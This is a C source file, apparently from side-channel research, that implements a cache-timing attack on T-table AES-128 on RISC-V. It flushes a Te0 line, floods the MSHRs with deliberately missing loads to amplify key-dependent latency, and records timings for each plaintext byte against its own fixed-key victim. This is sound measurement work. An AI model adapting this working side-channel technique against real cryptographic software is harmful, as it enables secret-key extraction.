/* FS-mode Evict+Spec+Time on AES-128 (byte 0 -> Te0), using rdtime.
 *
 * Port of evict_spec_time2.c to the full-system timer model: rdtime instead of
 * rdcycle (cycle CSR privileged + no PMU under the real kernel), cbo.flush for
 * eviction (user-legal via Zicbom).  Same MSHR/load-subsystem contention
 * gadget: right before the timed victim call, issue K independent loads that
 * all MISS (working set >> L2), saturating the L1-D MSHRs.  The victim's
 * first-round access to the flushed line, when it misses, must queue behind
 * the gadget's misses for an MSHR -> its latency is fully exposed, amplifying
 * exactly the key-dependent timing difference that Evict+Time alone leaves
 * buried under OoO overlap.
 *
 * Compare the per-p0 in-line-vs-rest delta here against fs_evict_time (the
 * un-amplified baseline) to measure the Spec-step amplification under the OS.
 *
 * argv: [target_line] [trials] [K_contention_loads]
 *
 * Build: riscv64-linux-gnu-gcc -O2 -static -march=rv64gc_zicbom -mabi=lp64d \
 *          attack/src/fs_evict_spec_time.c attack/src/aes_core.c -o attack/bin/fs_evict_spec_time
 */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include "aes_core.h"

static inline uint64_t rdtime(void){ uint64_t t; asm volatile("rdtime %0":"=r"(t)); return t; }
static inline void flush(volatile void*p){
    asm volatile("cbo.flush (%0)"::"r"(p):"memory");
    asm volatile("fence rw,rw":::"memory");
}
static uint64_t rng;
static inline uint64_t xs(void){ rng^=rng<<13; rng^=rng>>7; rng^=rng<<17; return rng; }
static const uint8_t KEY[16]={0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15};

#define GBUF_BYTES (4u*1024*1024)        /* 4 MiB >> 256 KiB L2 -> loads miss */
#define GSTRIDE    (64*5)                 /* spread across many sets */
#define KMAX       600
static uint8_t gbuf[GBUF_BYTES] __attribute__((aligned(64)));
static volatile uint64_t gsink;

int main(int argc,char**argv){
    int target_line=(argc>1)?atoi(argv[1]):0;
    int trials=(argc>2)?atoi(argv[2]):2000;   /* coarse timer -> more trials */
    int K=(argc>3)?atoi(argv[3]):128; if(K>KMAX)K=KMAX;
    rng=0x12345678abcdefULL;

    aes_gen_tables(); uint32_t rk[44]; aes_key_expand(KEY,rk);
    uint8_t*te0=(uint8_t*)aes_te0_base();
    volatile void*tgt=te0+target_line*64;

    for(unsigned i=0;i<GBUF_BYTES;i++) gbuf[i]=(uint8_t)i;   /* touch to map */
    printf("FS_EVICT_SPEC_TIME target_line=%d trials=%d K=%d k0=0x%02x (timer=rdtime)\n",
           target_line,trials,K,KEY[0]);

    uint64_t tmp[KMAX];
    uint8_t pt[16],ct[16];
    for(int p0=0;p0<256;p0++){
        uint64_t total=0;
        for(int t=0;t<trials;t++){
            for(int i=1;i<16;i++) pt[i]=(uint8_t)xs();
            pt[0]=(uint8_t)p0;
            /* evict victim target line + evict gadget lines so they miss */
            flush(tgt);
            for(int i=0;i<K;i++) flush(&gbuf[(size_t)i*GSTRIDE]);
            asm volatile("fence rw,rw":::"memory");
            uint64_t c0=rdtime();
            /* --- contention gadget: K independent MISS loads --- */
            for(int i=0;i<K;i++) tmp[i]=gbuf[(size_t)i*GSTRIDE];
            /* victim executes while gadget misses occupy the MSHRs */
            aes_encrypt(pt,ct,rk);
            uint64_t c1=rdtime();
            uint64_t s=0; for(int i=0;i<K;i++) s^=tmp[i];
            gsink ^= s ^ ct[0];
            total += (c1-c0);
        }
        printf("%d %llu\n", p0, (unsigned long long)((total*1000)/trials));
    }
    printf("DONE gsink=%llu\n",(unsigned long long)gsink);
    return 0;
}
